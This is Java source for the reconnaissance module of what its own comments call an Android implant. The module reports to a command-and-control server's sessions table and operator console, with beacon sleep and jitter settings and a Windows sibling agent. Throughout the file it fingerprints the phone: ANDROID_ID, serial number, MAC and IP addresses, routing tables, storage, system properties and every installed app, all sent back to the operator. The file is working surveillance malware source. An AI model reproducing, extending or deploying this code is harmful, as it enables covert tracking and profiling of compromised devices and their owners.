package yj;

import android.content.Context;
import android.os.Build;
import android.os.Environment;
import android.os.StatFs;
import android.provider.Settings;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.InputStreamReader;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * 上线元信息 + 情报收集。
 *
 * registerBody 的字段必须与 Windows 版 YjAgent.cs 的 RegisterBody() 对齐，
 * 否则服务端 sessions 表里两种植入体的字段会一半空一半有，操作台看起来
 * 很脏。服务端 core.py 的 _on_register 只认 hostname/username/os/arch/pid/
 * sleep/jitter/parent，其余全部塞进 meta，所以多出的字段不会报错。
 *
 * collect 的 scope：
 *   basic  设备指纹 + IP + 存储（默认，快，一次往返）
 *   apps   已安装应用列表（含包名/版本/是否系统应用）
 *   net    网络接口详情 + 路由表
 *   all    以上全部
 */
public final class Recon {

    private Recon() { }

    // ------------------------------------------------------- 上线元信息 ----
    public static Map<Object, Object> registerBody() {
        Map<Object, Object> d = new LinkedHashMap<Object, Object>();
        d.put("hostname", Build.MODEL == null ? "android" : Build.MODEL);
        d.put("username", Build.BRAND + " " + Build.DEVICE);
        d.put("os", "Android " + Build.VERSION.RELEASE);
        d.put("arch", System.getProperty("os.arch", "arm"));
        d.put("pid", (long) android.os.Process.myPid());
        d.put("sleep", (long) Cfg.SLEEP_SEC);
        d.put("jitter", (long) Cfg.JITTER_PCT);
        d.put("parent", "");
        d.put("ver", Cfg.VER);
        d.put("runtime", "ART " + System.getProperty("java.vm.version", "?"));
        d.put("lang", "java");
        d.put("sdk", (long) Build.VERSION.SDK_INT);
        d.put("manufacturer", Build.MANUFACTURER == null ? "" : Build.MANUFACTURER);
        d.put("fingerprint", Build.FINGERPRINT == null ? "" : Build.FINGERPRINT);
        try {
            d.put("pkg", Agent.ctx().getPackageName());
        } catch (Throwable t) {
            d.put("pkg", "?");
        }
        // 和握手 HELLO 里的是同一个值，给 HTTP/DNS「握手与 REGISTER 之间
        // 服务端重启过」的场景兜底（与 C# / Python 轨语义一致）。
        d.put("host_uid", hostUidHex());
        if (Agent.UPDATED_FROM != null && Agent.UPDATED_FROM.length() > 0)
            d.put("updated_from", Agent.UPDATED_FROM);
        java.util.List<Object> caps = new ArrayList<Object>();
        caps.add("update");
        d.put("caps", caps);
        return d;
    }

    private static byte[] _hostUid;
    private static boolean _hostUidDone;

    /**
     * 16 字节主机指纹：SHA256("yj-huid|" + ANDROID_ID) 前 16 字节。
     *
     * 同一台机器（同一 app 签名、同一用户）稳定，不同机器不同。ANDROID_ID
     * 在 Android 8+ 按签名密钥隔离，重装同签名 APK 不变；取不到返回 null，
     * 握手自动退回 v2，老路径行为不变。
     */
    public static byte[] hostUid() {
        if (_hostUidDone) return _hostUid;
        _hostUidDone = true;
        try {
            Context c = Agent.ctx();
            if (c == null) return null;
            String aid = Settings.Secure.getString(
                    c.getContentResolver(), Settings.Secure.ANDROID_ID);
            if (aid == null || aid.length() == 0) return null;
            byte[] pfx = ProtoGen.HOST_UID_PREFIX;
            byte[] aidB = aid.getBytes("UTF-8");
            byte[] raw = new byte[pfx.length + 1 + aidB.length];
            System.arraycopy(pfx, 0, raw, 0, pfx.length);
            raw[pfx.length] = '|';
            System.arraycopy(aidB, 0, raw, pfx.length + 1, aidB.length);
            byte[] h = Crypto.sha256(raw);
            byte[] uid = new byte[16];
            System.arraycopy(h, 0, uid, 0, 16);
            _hostUid = uid;
        } catch (Throwable t) {
            _hostUid = null;
        }
        return _hostUid;
    }

    public static String hostUidHex() {
        byte[] u = hostUid();
        return u == null ? "" : Crypto.hex(u);
    }

    // ---------------------------------------------------------- 情报收集 ----
    public static void collect(String scope, Agent.Emit emit) {
        String s = (scope == null || scope.length() == 0) ? "basic" : scope.toLowerCase();
        boolean all = "all".equals(s);
        StringBuilder sb = new StringBuilder();

        if (all || "basic".equals(s)) {
            device(sb);
            ips(sb);
            storage(sb);
            props(sb);
        }
        if (all || "apps".equals(s)) {
            apps(sb);
        }
        if (all || "net".equals(s)) {
            netIfaces(sb);
            routes(sb);
        }
        if (!all && !"basic".equals(s) && !"apps".equals(s) && !"net".equals(s)) {
            sb.append("未知 scope: ").append(s).append('\n')
              .append("可用: basic / apps / net / all");
        }
        emit.text(sb.toString());
    }

    static void device(StringBuilder sb) {
        sb.append("===== 设备 =====\n");
        sb.append("型号      ").append(Build.MODEL).append('\n');
        sb.append("厂商      ").append(Build.MANUFACTURER).append('\n');
        sb.append("品牌/设备 ").append(Build.BRAND).append(" / ").append(Build.DEVICE).append('\n');
        sb.append("系统      Android ").append(Build.VERSION.RELEASE)
          .append("  (API ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("指纹      ").append(Build.FINGERPRINT).append('\n');
        sb.append("架构      ").append(System.getProperty("os.arch", "?")).append('\n');
        sb.append("内核      ").append(System.getProperty("os.version", "?")).append('\n');
        try {
            sb.append("包名      ").append(Agent.ctx().getPackageName()).append('\n');
        } catch (Throwable t) { }
        try {
            Context c = Agent.ctx();
            String androidId = Settings.Secure.getString(
                    c.getContentResolver(), Settings.Secure.ANDROID_ID);
            sb.append("ANDROID_ID ").append(androidId).append('\n');
        } catch (Throwable t) { }
        sb.append("时区      ").append(java.util.TimeZone.getDefault().getID()).append('\n');
        sb.append("运行时长  ").append(upTime()).append('\n');
        sb.append('\n');
    }

    static String upTime() {
        try {
            long ms = android.os.SystemClock.elapsedRealtime();
            long s = ms / 1000;
            return String.format("%d天 %02d:%02d:%02d", s / 86400, (s % 86400) / 3600,
                    (s % 3600) / 60, s % 60);
        } catch (Throwable t) {
            return "?";
        }
    }

    static void ips(StringBuilder sb) {
        sb.append("===== 网络地址 =====\n");
        try {
            List<NetworkInterface> ifs = Collections.list(NetworkInterface.getNetworkInterfaces());
            for (NetworkInterface ni : ifs) {
                List<InetAddress> addrs = Collections.list(ni.getInetAddresses());
                for (InetAddress a : addrs) {
                    if (a instanceof Inet4Address) {
                        sb.append(String.format("%-10s %s%n", ni.getName(), a.getHostAddress()));
                    }
                }
            }
        } catch (Throwable t) {
            sb.append("枚举失败: ").append(t).append('\n');
        }
        sb.append('\n');
    }

    static void netIfaces(StringBuilder sb) {
        sb.append("===== 接口详情 =====\n");
        try {
            List<NetworkInterface> ifs = Collections.list(NetworkInterface.getNetworkInterfaces());
            for (NetworkInterface ni : ifs) {
                sb.append(ni.getName()).append("  up=").append(ni.isUp())
                  .append("  mtu=").append(ni.getMTU()).append('\n');
                try {
                    byte[] mac = ni.getHardwareAddress();
                    if (mac != null) {
                        StringBuilder m = new StringBuilder("  MAC ");
                        for (byte b : mac) m.append(String.format("%02x:", b & 0xFF));
                        m.setLength(m.length() - 1);
                        sb.append(m).append('\n');
                    }
                } catch (Throwable t) { }
                for (InetAddress a : Collections.list(ni.getInetAddresses())) {
                    sb.append("  ").append(a.getHostAddress()).append('\n');
                }
            }
        } catch (Throwable t) {
            sb.append("枚举失败: ").append(t).append('\n');
        }
        sb.append('\n');
    }

    static void routes(StringBuilder sb) {
        sb.append("===== 路由 =====\n");
        String[] files = { "/proc/net/route", "/proc/net/ipv6_route" };
        for (String f : files) {
            sb.append("-- ").append(f).append(" --\n");
            BufferedReader r = null;
            try {
                r = new BufferedReader(new FileReader(f));
                String line;
                int n = 0;
                while ((line = r.readLine()) != null && n < 40) {
                    sb.append(line).append('\n');
                    n++;
                }
            } catch (Throwable t) {
                sb.append("读取失败: ").append(t).append('\n');
            } finally {
                try { if (r != null) r.close(); } catch (Throwable t) { }
            }
        }
        sb.append('\n');
    }

    static void storage(StringBuilder sb) {
        sb.append("===== 存储 =====\n");
        try {
            File ext = Environment.getExternalStorageDirectory();
            StatFs st = new StatFs(ext.getAbsolutePath());
            long total = (long) st.getBlockCount() * st.getBlockSize();
            long free = (long) st.getAvailableBlocks() * st.getBlockSize();
            sb.append("外部存储  ").append(ext.getAbsolutePath()).append('\n');
            sb.append("  总计    ").append(human(total)).append('\n');
            sb.append("  可用    ").append(human(free)).append('\n');
        } catch (Throwable t) {
            sb.append("外部存储读取失败: ").append(t).append('\n');
        }
        try {
            StatFs st = new StatFs("/data");
            long total = (long) st.getBlockCount() * st.getBlockSize();
            long free = (long) st.getAvailableBlocks() * st.getBlockSize();
            sb.append("数据分区  /data\n");
            sb.append("  总计    ").append(human(total)).append('\n');
            sb.append("  可用    ").append(human(free)).append('\n');
        } catch (Throwable t) { }
        sb.append('\n');
    }

    static String human(long n) {
        String[] u = { "B", "KB", "MB", "GB", "TB" };
        double v = n;
        int i = 0;
        while (v >= 1024 && i < u.length - 1) { v /= 1024; i++; }
        return String.format("%.2f %s", v, u[i]);
    }

    static void props(StringBuilder sb) {
        sb.append("===== 关键属性 =====\n");
        String[] keys = { "ro.product.model", "ro.product.brand", "ro.build.version.release",
                          "ro.build.version.sdk", "ro.product.cpu.abi", "ro.serialno",
                          "ro.debuggable", "ro.secure", "ro.build.tags" };
        for (String k : keys) {
            String v = getProp(k);
            if (v != null && v.length() > 0) sb.append(String.format("%-28s %s%n", k, v));
        }
        sb.append('\n');
    }

    static String getProp(String key) {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[] { "/system/bin/getprop", key });
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line = r.readLine();
            r.close();
            return line;
        } catch (Throwable t) {
            return null;
        } finally {
            try { if (p != null) p.destroy(); } catch (Throwable t) { }
        }
    }

    static void apps(StringBuilder sb) {
        sb.append("===== 已安装应用 =====\n");
        try {
            Context c = Agent.ctx();
            List<android.content.pm.ApplicationInfo> list =
                    c.getPackageManager().getInstalledApplications(0);
            List<String> lines = new ArrayList<String>();
            for (android.content.pm.ApplicationInfo ai : list) {
                String name;
                try {
                    name = String.valueOf(c.getPackageManager().getApplicationLabel(ai));
                } catch (Throwable t) {
                    name = "?";
                }
                boolean sys = (ai.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0;
                String ver = "?";
                try {
                    ver = c.getPackageManager().getPackageInfo(ai.packageName, 0).versionName;
                } catch (Throwable t) { }
                lines.add(String.format("%-40s %-14s %s%s", ai.packageName, ver,
                        name, sys ? "  [系统]" : ""));
            }
            Collections.sort(lines);
            for (String l : lines) sb.append(l).append('\n');
            sb.append("共 ").append(lines.size()).append(" 个应用\n\n");
        } catch (Throwable t) {
            sb.append("枚举失败: ").append(t).append('\n');
        }
    }

    static File unused(File f) { return f; }
}
